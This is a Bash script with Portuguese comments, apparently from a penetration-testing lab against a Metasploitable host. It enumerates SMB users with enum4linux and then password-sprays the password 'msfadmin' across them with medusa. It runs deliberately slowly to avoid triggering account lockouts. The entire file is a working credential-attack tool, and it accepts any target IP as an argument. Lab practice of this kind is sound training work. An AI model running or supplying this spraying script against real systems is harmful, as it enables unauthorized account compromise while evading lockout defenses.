#!/usr/bin/env bash
#
# 03-spray-smb.sh — Enumeracao de usuarios + password spraying no SMB
# Uso: ./03-spray-smb.sh <IP_DO_ALVO>
#
set -euo pipefail

ALVO="${1:-192.168.56.102}"
USUARIOS="wordlists/usuarios.txt"
ENUM="docs/enum-smb.txt"
LOG="docs/resultado-smb.log"

echo "[*] ETAPA 1 — Enumerando usuarios do SMB em $ALVO ..."
enum4linux -U "$ALVO" | tee "$ENUM" || true
echo "[+] Enumeracao salva em: $ENUM"
echo "    (adicione os usuarios encontrados em $USUARIOS)"

echo
echo "[*] ETAPA 2 — Password spraying (1 senha x todos os usuarios) ..."
# -t 1 -> deliberadamente devagar, para nao disparar bloqueios de conta
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -p "msfadmin" \
       -M smbnt \
       -t 1 -v 4 \
       -O "$LOG"

echo
echo "[+] Finalizado. Resultado em: $LOG"
echo "[+] Validar manualmente com:  smbclient -L //$ALVO -U msfadmin"
